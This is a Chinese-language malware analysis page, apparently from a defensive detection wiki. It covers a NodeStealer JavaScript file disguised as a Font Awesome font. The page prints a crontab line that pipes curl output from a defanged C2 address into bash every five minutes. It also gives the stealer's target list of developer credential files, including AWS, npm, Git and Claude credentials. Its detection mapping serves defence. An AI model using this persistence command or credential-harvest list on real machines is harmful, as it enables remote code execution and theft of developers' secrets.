---
title: "Cross-Platform 2026-12 AI 时代开发者窃密器 NodeStealer fa-solid-400.woff2（伪装字体直偷 .claude/.credentials.json + AWS/NPM/Git + 5 分钟 crontab 实样）"
type: sample-analysis
track: "密码框诱导"
platform: "Cross-Platform"
family: "NodeStealer-DevBox-ClaudeCreds"
sha256: "81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993"
first_seen: "2026-12-05"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\81079ba0fd198c73\81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.js"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.zip"
parent_page: "[事件] 密码管理器主密码钓鱼（LastPass假维护与遗产继承及1Password告警与KeeLoader）.md"
attack_surface: ["Developer-AIAgent-Credential-Theft", "SupplyChain-FontFile-JS-Disguise", "Linux-macOS-Crontab-Persistence"]
coercion_mechanisms: ["malicious-frontend-repo-woff2-asset-trojanization"]
evasion_techniques: ["font-awesome-woff2-extension-masquerade", "ai-coding-agent-claude-credentials-targeting", "5min-crontab-curl-pipe-bash-c2"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# Cross-Platform 2026-12 AI 时代开发者窃密器 NodeStealer fa-solid-400.woff2（伪装字体直偷 .claude/.credentials.json + AWS/NPM/Git + 5 分钟 crontab 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993` |
| **归档 SHA-256（MalwareBazaar）** | `81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993` |
| **原始文件名 / 类型** | `fa-solid-400.woff2` / `js`（`1,340` B） |
| **所属赛道 / 平台 / 家族** | `密码框诱导` / `Cross-Platform` / `NodeStealer-DevBox-ClaudeCreds` |
| **首次捕获日期 / 情报标签** | `2026-12-05` / `ContagiousInterview, github, js, NodeStealer, script, US, vscode` |
| **本地解包实样路径** | [81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.js](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/81079ba0fd198c73/81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.js) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\81079ba0fd198c73\81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.js`) |
| **本地原始加密归档路径** | [81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\81079ba0fd198c73bccbcf7ae157d8aaf59c9faccd0c72623d7c399f3469a993.zip`) |
| **挂载父页面** | [[[事件] 密码管理器主密码钓鱼（LastPass假维护与遗产继承及1Password告警与KeeLoader）]] |

## 2. 实样深度逆向摘要

2026-12-05 实时捕获的 **全库最具 2026 AI 编程智能体时代前瞻价值的开发者凭据窃密实样——`fa-solid-400.woff2`**（1,340 字节，`NodeStealer`）。攻击者将纯 Node.js 窃密体伪装成前端项目中最司空见惯的 **Font Awesome 图标字体文件 `fa-solid-400.woff2`** 混入开发仓库/依赖包，一旦在开发者本机或 CI/CD `DEVBOX` 被加载，立刻精准收割五大现代研发核心凭据文件——**`.aws/credentials`、`.pypirc`、`.npmrc`、`.git-credentials` 以及 AI 编程助手凭据 `.claude/.credentials.json`**（同时回传 `GITHUB_REPOSITORY` 环境变量），并立即写入每 5 分钟回连的持久化计划任务 **`*/5 * * * * curl -s -m 10 hxxp://193[.]32[.]204[.]199:8080/c2/$(hostname) | bash >/dev/null 2>&1 #ghc2`**！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`js` / `1,340` 字节
- **提取网络指标（已去活）**：`hxxp://193[.]32[.]204[.]199:8080, hxxp://193[.]32[.]204[.]199:8080/c2/$(hostname`
- 2026 AI 编程代理凭据首例在野实证源码：`var files = [".aws/credentials", ".pypirc", ".npmrc", ".git-credentials", ".claude/.credentials.json"]` + `process.env.GITHUB_REPOSITORY`。
- 字体扩展名伪装 + 5 分钟 crontab 后门：`fa-solid-400.woff2` 实为纯 JS，落地即向 `crontab` 植入 `curl ...:8080/c2/$(hostname) | bash #ghc2`。

## 4. 真实诱导与攻击链还原

以开源/面试前端项目混入伪装成 `fa-solid-400.woff2` 字体的恶意 Node.js 模块 -> 开发者运行构建或测试脚本时静默触发 -> 秒级席卷 AWS/PyPI/NPM/Git 与 Claude AI 编程代理凭据并植入 5 分钟定时远程 Shell 后门。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.woff2`/`.png`/`.css` 等静态资源文件实际为 Node.js 脚本且读取 `.claude/.credentials.json`/`.aws/credentials`/`.npmrc` 直接 100% 静态判黑；`HSDR` 对研发工作站 `node` 进程读取多款敏感凭据文件或修改 `crontab` 实施最高级别熔断！
